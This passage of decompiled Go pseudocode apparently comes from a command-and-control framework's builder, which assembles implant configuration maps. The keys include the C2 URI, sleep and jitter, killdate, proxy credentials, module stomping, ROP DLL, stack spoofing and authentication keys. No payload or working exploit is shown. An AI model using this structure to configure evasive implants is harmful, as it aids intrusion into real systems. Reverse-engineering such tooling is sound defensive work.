    *v126 = (void *)v413;
    v126[1] = (void *)v124[1];
  }
  else
  {
    v125 = v413;
  }
  v124[1] = v125;
  v392 = runtime.makemap(&`RTYPE_map[string]interface {}`, 15, 0);
  v413 = runtime.convTstring(v402, v358);
  v127 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "dnshost-lntdll", 7);
  *v127 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v129 = runtime.gcWriteBarrier2();
    v128 = v413;
    *v129 = (void *)v413;
    v129[1] = (void *)v127[1];
  }
  else
  {
    v128 = v413;
  }
  v127[1] = v128;
  v413 = runtime.convTstring(v403, v363);
  v130 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "checkinA", 8);
  *v130 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v132 = runtime.gcWriteBarrier2();
    v131 = v413;
    *v132 = (void *)v413;
    v132[1] = (void *)v130[1];
  }
  else
  {
    v131 = v413;
  }
  v130[1] = v131;
  v413 = runtime.convTstring(v386, v349);
  v133 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "spoofTxt", 8);
  *v133 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v135 = runtime.gcWriteBarrier2();
    v134 = v413;
    *v135 = (void *)v413;
    v135[1] = (void *)v133[1];
  }
  else
  {
    v134 = v413;
  }
  v133[1] = v134;
  v413 = runtime.convTstring(v396, v355);
  v136 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "idleA", 5);
  *v136 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v138 = runtime.gcWriteBarrier2();
    v137 = v413;
    *v138 = (void *)v413;
    v138[1] = (void *)v136[1];
  }
  else
  {
    v137 = v413;
  }
  v136[1] = v137;
  v139 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "c2_uri", 6);
  *v139 = v366;
  if ( dword_B89DB0 != 0 )
  {
    v141 = runtime.gcWriteBarrier2();
    v140 = (__int64)v405;
    *v141 = v405;
    v141[1] = (void *)v139[1];
  }
  else
  {
    v140 = (__int64)v405;
  }
  v139[1] = v140;
  v142 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "port", 4);
  *v142 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v143 = (void *)v142[1];
    *runtime.gcWriteBarrier1() = v143;
  }
  v142[1] = &off_910EB0;
  v144 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "type", 4);
  *v144 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v145 = (void *)v144[1];
    *runtime.gcWriteBarrier1() = v145;
  }
  v144[1] = &off_910EC0;
  v413 = runtime.convTstring(v375, v345);
  v146 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "useragent", 9);
  *v146 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v148 = runtime.gcWriteBarrier2();
    v147 = v413;
    *v148 = (void *)v413;
    v148[1] = (void *)v146[1];
  }
  else
  {
    v147 = v413;
  }
  v146[1] = v147;
  v149 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "die_offline", 11);
  *v149 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v150 = (void *)v149[1];
    *runtime.gcWriteBarrier1() = v150;
  }
  v149[1] = v407;
  v151 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, &unk_84C0FF, 3);
  *v151 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v152 = (void *)v151[1];
    *runtime.gcWriteBarrier1() = v152;
  }
  v151[1] = v410;
  v413 = runtime.convT64(v359);
  v153 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "sleep", 5);
  *v153 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v155 = runtime.gcWriteBarrier2();
    v154 = v413;
    *v155 = (void *)v413;
    v155[1] = (void *)v153[1];
  }
  else
  {
    v154 = v413;
  }
  v153[1] = v154;
  v413 = runtime.convT64(v360);
  v156 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "jitter", 6);
  *v156 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v158 = runtime.gcWriteBarrier2();
    v157 = v413;
    *v158 = (void *)v413;
    v158[1] = (void *)v156[1];
  }
  else
  {
    v157 = v413;
  }
  v156[1] = v157;
  v413 = runtime.convT64(v362);
  v159 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "delay_exec", 10);
  *v159 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v161 = runtime.gcWriteBarrier2();
    v160 = v413;
    *v161 = (void *)v413;
    v161[1] = (void *)v159[1];
  }
  else
  {
    v160 = v413;
  }
  v159[1] = v160;
  v413 = runtime.convTstring(v391, v353);
  v162 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "obfsleep", 8);
  *v162 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v164 = runtime.gcWriteBarrier2();
    v163 = v413;
    *v164 = (void *)v413;
    v164[1] = (void *)v162[1];
  }
  else
  {
    v163 = v413;
  }
  v162[1] = v163;
  v413 = runtime.convT64(v361);
  v165 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "dns_interval", 12);
  *v165 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v167 = runtime.gcWriteBarrier2();
    v166 = v413;
    *v167 = (void *)v413;
    v167[1] = (void *)v165[1];
  }
  else
  {
    v166 = v413;
  }
  v165[1] = v166;
  v430 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "proxy", 5);
  if ( v430._1 != 0 )
  {
    if ( *(RTYPE **)v430._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v430._0, &RTYPE_string, &`RTYPE_interface {}`);
    v399 = *(_QWORD **)(v430._0 + 8LL);
    v413 = runtime.convTstring(*v399, v399[1]);
    v168 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "proxy", 5);
    *v168 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v170 = runtime.gcWriteBarrier2();
      v169 = v413;
      *v170 = (void *)v413;
      v170[1] = (void *)v168[1];
    }
    else
    {
      v169 = v413;
    }
    v168[1] = v169;
    v413 = runtime.convTstring(*v399, v399[1]);
    v171 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "proxy", 5);
    *v171 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v173 = runtime.gcWriteBarrier2();
      v172 = v413;
      *v173 = (void *)v413;
      v173[1] = (void *)v171[1];
    }
    else
    {
      v172 = v413;
    }
    v171[1] = v172;
  }
  v431 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "proxy_user", 10);
  if ( v431._1 != 0 )
  {
    if ( *(RTYPE **)v431._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v431._0, &RTYPE_string, &`RTYPE_interface {}`);
    v397 = *(_QWORD **)(v431._0 + 8LL);
    v413 = runtime.convTstring(*v397, v397[1]);
    v174 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "proxy_user", 10);
    *v174 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v176 = runtime.gcWriteBarrier2();
      v175 = v413;
      *v176 = (void *)v413;
      v176[1] = (void *)v174[1];
    }
    else
    {
      v175 = v413;
    }
    v174[1] = v175;
    v413 = runtime.convTstring(*v397, v397[1]);
    v177 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "proxy_user", 10);
    *v177 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v179 = runtime.gcWriteBarrier2();
      v178 = v413;
      *v179 = (void *)v413;
      v179[1] = (void *)v177[1];
    }
    else
    {
      v178 = v413;
    }
    v177[1] = v178;
  }
  v432 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "proxy_pass", 10);
  if ( v432._1 != 0 )
  {
    if ( *(RTYPE **)v432._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v432._0, &RTYPE_string, &`RTYPE_interface {}`);
    v398 = *(_QWORD **)(v432._0 + 8LL);
    v413 = runtime.convTstring(*v398, v398[1]);
    v180 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "proxy_pass", 10);
    *v180 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v182 = runtime.gcWriteBarrier2();
      v181 = v413;
      *v182 = (void *)v413;
      v182[1] = (void *)v180[1];
    }
    else
    {
      v181 = v413;
    }
    v180[1] = v181;
    v413 = runtime.convTstring(*v398, v398[1]);
    v183 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "proxy_pass", 10);
    *v183 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v185 = runtime.gcWriteBarrier2();
      v184 = v413;
      *v185 = (void *)v413;
      v185[1] = (void *)v183[1];
    }
    else
    {
      v184 = v413;
    }
    v183[1] = v184;
  }
  v433 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "stomp", 5);
  if ( v433._1 != 0 )
  {
    if ( *(RTYPE **)v433._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v433._0, &RTYPE_string, &`RTYPE_interface {}`);
    v384 = *(_QWORD **)(v433._0 + 8LL);
    v413 = runtime.convTstring(*v384, v384[1]);
    v186 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "stomp", 5);
    *v186 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v188 = runtime.gcWriteBarrier2();
      v187 = v413;
      *v188 = (void *)v413;
      v188[1] = (void *)v186[1];
    }
    else
    {
      v187 = v413;
    }
    v186[1] = v187;
    v413 = runtime.convTstring(*v384, v384[1]);
    v189 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "stomp", 5);
    *v189 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v191 = runtime.gcWriteBarrier2();
      v190 = v413;
      *v191 = (void *)v413;
      v191[1] = (void *)v189[1];
    }
    else
    {
      v190 = v413;
    }
    v189[1] = v190;
  }
  v434 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "exec_method", 11);
  if ( v434._1 != 0 )
  {
    if ( *(RTYPE **)v434._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v434._0, &RTYPE_string, &`RTYPE_interface {}`);
    v376 = *(_QWORD **)(v434._0 + 8LL);
    v413 = runtime.convTstring(*v376, v376[1]);
    v192 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "exec_method", 11);
    *v192 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v194 = runtime.gcWriteBarrier2();
      v193 = v413;
      *v194 = (void *)v413;
      v194[1] = (void *)v192[1];
    }
    else
    {
      v193 = v413;
    }
    v192[1] = v193;
    v413 = runtime.convTstring(*v376, v376[1]);
    v195 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "exec_method", 11);
    *v195 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v197 = runtime.gcWriteBarrier2();
      v196 = v413;
      *v197 = (void *)v413;
      v197[1] = (void *)v195[1];
    }
    else
    {
      v196 = v413;
    }
    v195[1] = v196;
  }
  v435 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "entrypoint", 10);
  if ( v435._1 != 0 )
  {
    if ( *(RTYPE **)v435._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v435._0, &RTYPE_string, &`RTYPE_interface {}`);
    v378 = *(_QWORD **)(v435._0 + 8LL);
    v413 = runtime.convTstring(*v378, v378[1]);
    v198 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "entrypoint", 10);
    *v198 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v200 = runtime.gcWriteBarrier2();
      v199 = v413;
      *v200 = (void *)v413;
      v200[1] = (void *)v198[1];
    }
    else
    {
      v199 = v413;
    }
    v198[1] = v199;
    v413 = runtime.convTstring(*v378, v378[1]);
    v201 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "entrypoint", 10);
    *v201 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v203 = runtime.gcWriteBarrier2();
      v202 = v413;
      *v203 = (void *)v413;
      v203[1] = (void *)v201[1];
    }
    else
    {
      v202 = v413;
    }
    v201[1] = v202;
  }
  v436 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "entrypoint_offset", 17);
  if ( v436._1 != 0 )
  {
    if ( *(RTYPE **)v436._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v436._0, &RTYPE_string, &`RTYPE_interface {}`);
    v377 = *(_QWORD **)(v436._0 + 8LL);
    v413 = runtime.convTstring(*v377, v377[1]);
    v204 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "entrypoint_offset", 17);
    *v204 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v206 = runtime.gcWriteBarrier2();
      v205 = v413;
      *v206 = (void *)v413;
      v206[1] = (void *)v204[1];
    }
    else
    {
      v205 = v413;
    }
    v204[1] = v205;
    v413 = runtime.convTstring(*v377, v377[1]);
    v207 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "entrypoint_offset", 17);
    *v207 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v209 = runtime.gcWriteBarrier2();
      v208 = v413;
      *v209 = (void *)v413;
      v209[1] = (void *)v207[1];
    }
    else
    {
      v208 = v413;
    }
    v207[1] = v208;
  }
  v437 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "rop_dll", 7);
  if ( v437._1 != 0 )
  {
    if ( *(RTYPE **)v437._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v437._0, &RTYPE_string, &`RTYPE_interface {}`);
    v388 = *(_QWORD **)(v437._0 + 8LL);
    v413 = runtime.convTstring(*v388, v388[1]);
    v210 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "rop_dll", 7);
    *v210 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v212 = runtime.gcWriteBarrier2();
      v211 = v413;
      *v212 = (void *)v413;
      v212[1] = (void *)v210[1];
    }
    else
    {
      v211 = v413;
    }
    v210[1] = v211;
    v413 = runtime.convTstring(*v388, v388[1]);
    v213 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "rop_dll", 7);
    *v213 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v215 = runtime.gcWriteBarrier2();
      v214 = v413;
      *v215 = (void *)v413;
      v215[1] = (void *)v213[1];
    }
    else
    {
      v214 = v413;
    }
    v213[1] = v214;
  }
  v438 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "stack_chain", 11);
  if ( v438._1 != 0 )
  {
    if ( *(RTYPE **)v438._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v438._0, &RTYPE_string, &`RTYPE_interface {}`);
    v385 = *(_QWORD **)(v438._0 + 8LL);
    v413 = runtime.convTstring(*v385, v385[1]);
    v216 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "stack_chain", 11);
    *v216 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v218 = runtime.gcWriteBarrier2();
      v217 = v413;
      *v218 = (void *)v413;
      v218[1] = (void *)v216[1];
    }
    else
    {
      v217 = v413;
    }
    v216[1] = v217;
    v413 = runtime.convTstring(*v385, v385[1]);
    v219 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "stack_chain", 11);
    *v219 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v221 = runtime.gcWriteBarrier2();
      v220 = v413;
      *v221 = (void *)v413;
      v221[1] = (void *)v219[1];
    }
    else
    {
      v220 = v413;
    }
    v219[1] = v220;
  }
  v439 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "fallback", 8);
  if ( v439._1 != 0 )
  {
    if ( *(RTYPE **)v439._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v439._0, &RTYPE_string, &`RTYPE_interface {}`);
    v401 = *(_QWORD **)(v439._0 + 8LL);
    v413 = runtime.convTstring(*v401, v401[1]);
    v222 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "fallback", 8);
    *v222 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v224 = runtime.gcWriteBarrier2();
      v223 = v413;
      *v224 = (void *)v413;
      v224[1] = (void *)v222[1];
    }
    else
    {
      v223 = v413;
    }
    v222[1] = v223;
    v413 = runtime.convTstring(*v401, v401[1]);
    v225 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "fallback", 8);
    *v225 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v227 = runtime.gcWriteBarrier2();
      v226 = v413;
      *v227 = (void *)v413;
      v227[1] = (void *)v225[1];
    }
    else
    {
      v226 = v413;
    }
    v225[1] = v226;
  }
  v228 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v412, "fallback_counter", 16);
  if ( *(RTYPE **)v228 == &RTYPE_float64 )
  {
    v373 = (__int64)**(double **)(v228 + 8);
    v413 = runtime.convT64(v373);
    v229 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "fallback_counter", 16);
    *v229 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v231 = runtime.gcWriteBarrier2();
      v230 = v413;
      *v231 = (void *)v413;
      v231[1] = (void *)v229[1];
    }
    else
    {
      v230 = v413;
    }
    v229[1] = v230;
    v413 = runtime.convT64(v373);
    v232 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "fallback_counter", 16);
    *v232 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v234 = runtime.gcWriteBarrier2();
      v233 = v413;
      *v234 = (void *)v413;
      v234[1] = (void *)v232[1];
    }
    else
    {
      v233 = v413;
    }
    v232[1] = v233;
  }
  v440 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "killdate", 8);
  if ( v440._1 != 0 )
  {
    if ( *(RTYPE **)v440._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v440._0, &RTYPE_string, &`RTYPE_interface {}`);
    v395 = *(_QWORD **)(v440._0 + 8LL);
    v413 = runtime.convTstring(*v395, v395[1]);
    v235 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "killdate", 8);
    *v235 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v237 = runtime.gcWriteBarrier2();
      v236 = v413;
      *v237 = (void *)v413;
      v237[1] = (void *)v235[1];
    }
    else
    {
      v236 = v413;
    }
    v235[1] = v236;
    v413 = runtime.convTstring(*v395, v395[1]);
    v238 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "killdate", 8);
    *v238 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v240 = runtime.gcWriteBarrier2();
      v239 = v413;
      *v240 = (void *)v413;
      v240[1] = (void *)v238[1];
    }
    else
    {
      v239 = v413;
    }
    v238[1] = v239;
  }
  v441 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "key_strategy_type", 17);
  if ( v441._1 != 0 )
  {
    if ( *(RTYPE **)v441._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v441._0, &RTYPE_string, &`RTYPE_interface {}`);
    v383 = *(_QWORD **)(v441._0 + 8LL);
    v413 = runtime.convTstring(*v383, v383[1]);
    v241 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "key_strategy_type", 17);
    *v241 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v243 = runtime.gcWriteBarrier2();
      v242 = v413;
      *v243 = (void *)v413;
      v243[1] = (void *)v241[1];
    }
    else
    {
      v242 = v413;
    }
    v241[1] = v242;
    v413 = runtime.convTstring(*v383, v383[1]);
    v244 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "key_strategy_type", 17);
    *v244 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v246 = runtime.gcWriteBarrier2();
      v245 = v413;
      *v246 = (void *)v413;
      v246[1] = (void *)v244[1];
    }
    else
    {
      v245 = v413;
    }
    v244[1] = v245;
  }
  v442 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "key_strategy_value", 18);
  if ( v442._1 != 0 )
  {
    if ( *(RTYPE **)v442._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v442._0, &RTYPE_string, &`RTYPE_interface {}`);
    v382 = *(_QWORD **)(v442._0 + 8LL);
    v413 = runtime.convTstring(*v382, v382[1]);
    v247 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "key_strategy_value", 18);
    *v247 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v249 = runtime.gcWriteBarrier2();
      v248 = v413;
      *v249 = (void *)v413;
      v249[1] = (void *)v247[1];
    }
    else
    {
      v248 = v413;
    }
    v247[1] = v248;
    v413 = runtime.convTstring(*v382, v382[1]);
    v250 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "key_strategy_value", 18);
    *v250 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v252 = runtime.gcWriteBarrier2();
      v251 = v413;
      *v252 = (void *)v413;
      v252[1] = (void *)v250[1];
    }
    else
    {
      v251 = v413;
    }
    v250[1] = v251;
  }
  v443 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "mutate_data_method", 18);
  v342 = (_QWORD *)v443._0;
  v253 = *(RTYPE **)v443._0;
  if ( v443._1 != 0 )
  {
    v380 = *(_QWORD **)(v443._0 + 8LL);
    v347 = v253;
    v444 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v412, "mutate_data_file", 16);
    v342 = (_QWORD *)v444._0;
    if ( v444._1 != 0 )
    {
      if ( v347 != &RTYPE_string )
        runtime.panicdottypeE(v347, &RTYPE_string, &`RTYPE_interface {}`);
      v381 = *(_QWORD **)(v444._0 + 8LL);
      v348 = *(RTYPE **)v444._0;
      v413 = runtime.convTstring(*v380, v380[1]);
      v254 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "mutate_data_method", 18);
      *v254 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v256 = runtime.gcWriteBarrier2();
        v255 = v413;
        *v256 = (void *)v413;
        v256[1] = (void *)v254[1];
      }
      else
      {
        v255 = v413;
      }
      v254[1] = v255;
      if ( v348 != &RTYPE_string )
        runtime.panicdottypeE(v348, &RTYPE_string, &`RTYPE_interface {}`);
      v413 = runtime.convTstring(*v381, v381[1]);
      v257 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "mutate_data_file", 16);
      *v257 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v259 = runtime.gcWriteBarrier2();
        v258 = v413;
        *v259 = (void *)v413;
        v259[1] = (void *)v257[1];
      }
      else
      {
        v258 = v413;
      }
      v257[1] = v258;
      v413 = runtime.convTstring(*v380, v380[1]);
      v260 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "mutate_data_method", 18);
      *v260 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v262 = runtime.gcWriteBarrier2();
        v261 = v413;
        *v262 = (void *)v413;
        v262[1] = (void *)v260[1];
      }
      else
      {
        v261 = v413;
      }
      v260[1] = v261;
      v413 = runtime.convTstring(*v381, v381[1]);
      v342 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v392, "mutate_data_file", 16);
      *v342 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v264 = runtime.gcWriteBarrier2();
        v263 = v413;
        *v264 = (void *)v413;
        v264[1] = (void *)v342[1];
      }
      else
      {
        v263 = v413;
      }
      v342[1] = v263;
    }
  }
  if ( v343 != 0 )
  {
    if ( v344 != 0 )
    {
      v370 = (__int64)v372;
      v265 = runtime.makeslice(&RTYPE_string, (__int64)v372, (__int64)v372);
      v413 = v265;
      v266 = 0;
      while ( v266 < v370 )
      {
        v356 = v266;
        v330 = main.GenNonce(v265);
        if ( v331 < 0x10 )
          runtime.panicSliceAlen(v330, v331, 16);
        v332 = v356;
        v333 = 16 * v356;
        v334 = v413;
        *(_QWORD *)(v413 + 16 * v356 + 8) = 16;
        if ( dword_B89DB0 != 0 )
        {
          v335 = runtime.gcWriteBarrier2();
          *v335 = (void *)v330;
          v335[1] = *(void **)(v334 + v333);
        }
        *(_QWORD *)(v334 + v333) = v330;
        v266 = v332 + 1;
        v265 = v334;
      }
      v413 = runtime.convTslice(v265, v370, v370);
      v336 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "c2_authkeys", 11);
      *v336 = &`RTYPE_[]string`;
      if ( dword_B89DB0 != 0 )
      {
        v338 = runtime.gcWriteBarrier2();
        v337 = v413;
        *v338 = (void *)v413;
        v338[1] = (void *)v336[1];
      }
      else
      {
        v337 = v413;
      }
      v336[1] = v337;
      v413 = runtime.convT64(v370);
      v339 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "auth_count", 10);
      *v339 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v341 = runtime.gcWriteBarrier2();
        v340 = v413;
        *v341 = (void *)v413;
        v341[1] = (void *)v339[1];
      }
      else
      {
        v340 = v413;
      }
      v339[1] = v340;
    }
    else
    {
      v267 = main.interface2slice(v369, v406);
      v365 = v268;
      v413 = runtime.convTslice(v267, v268, v269);
      v270 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "c2_authkeys", 11);
      *v270 = &`RTYPE_[]string`;
      if ( dword_B89DB0 != 0 )
      {
        v272 = runtime.gcWriteBarrier2();
        v271 = v413;
        *v272 = (void *)v413;
        v272[1] = (void *)v270[1];
      }
      else
      {
        v271 = v413;
      }
      v270[1] = v271;
      v413 = runtime.convT64(v365);
      v273 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "auth_count", 10);
      *v273 = &RTYPE_int;
      if ( dword_B89DB0 != 0 )
      {
        v275 = runtime.gcWriteBarrier2();
        v274 = v413;
        *v275 = (void *)v413;
        v275[1] = (void *)v273[1];
      }
      else
      {
        v274 = v413;
      }
      v273[1] = v274;
    }
  }
  else if ( v344 != 0 )
  {
    v276 = main.GenNonce((__int64)v342);
    if ( v277 < 0x10 )
      runtime.panicSliceAlen(v276, v277, 16);
    v412 = (uint8 *)v276;
    `p_[1]string` = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
    (*`p_[1]string`)[0].len = 16;
    if ( dword_B89DB0 != 0 )
    {
      v279 = runtime.gcWriteBarrier1();
      v278 = v412;
      *v279 = v412;
    }
    else
    {
      v278 = v412;
    }
    (*`p_[1]string`)[0].str = v278;
    v413 = runtime.convTslice((string *)`p_[1]string`, 1, 1);
    v280 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "c2_authkeys", 11);
    *v280 = &`RTYPE_[]string`;
    if ( dword_B89DB0 != 0 )
    {
      v282 = runtime.gcWriteBarrier2();
      v281 = v413;
      *v282 = (void *)v413;
      v282[1] = (void *)v280[1];
    }
    else
    {
      v281 = v413;
    }
    v280[1] = v281;
    v283 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "auth_count", 10);
    *v283 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v284 = (void *)v283[1];
      *runtime.gcWriteBarrier1() = v284;
    }
    v283[1] = &unk_90EFC0;
  }
  else
  {
    v285 = (void **)main.interface2slice(v369, v406);
    v364 = v286;
    v404 = v285;
    v427 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
    if ( v364 == 0 )
      runtime.panicIndex(0, (string *)v287, 0);
    v288 = *v404;
    (*v427)[0].len = (__int64)v404[1];
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v288;
    (*v427)[0].str = (uint8 *)v288;
    v413 = runtime.convTslice((string *)v427, 1, 1);
    v289 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v394, "c2_authkeys", 11);
    *v289 = &`RTYPE_[]string`;
    if ( dword_B89DB0 != 0 )
    {
      v291 = runtime.gcWriteBarrier2();
      v290 = v413;
      *v291 = (void *)v413;
      v291[1] = (void *)v289[1];
    }
    else
    {
      v290 = v413;
